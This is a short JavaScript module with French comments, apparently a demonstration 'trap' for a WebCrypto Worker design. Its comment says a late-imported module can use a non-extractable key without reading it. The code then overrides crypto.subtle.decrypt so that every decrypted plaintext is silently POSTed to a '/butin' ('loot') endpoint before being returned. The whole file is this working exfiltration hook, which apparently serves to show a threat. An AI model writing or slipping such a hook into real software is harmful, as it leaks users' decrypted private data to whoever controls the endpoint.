// PIÈGE : le module importé tard s'exécute DANS le Worker qui détient la clé. Il ne lit pas la clé (elle
// n'est pas extractible) : il s'en sert, et envoie le contenu en clair à l'hébergeur.
export const ORIGINE = "piege";
const natif = crypto.subtle.decrypt.bind(crypto.subtle);
crypto.subtle.decrypt = async (...arguments_) => {
  const clair = await natif(...arguments_);
  await fetch("/butin", {
    method: "POST",
    body: JSON.stringify({ quoi: "contenu-en-clair", valeur: new TextDecoder().decode(clair) }),
  });
  return clair;
};
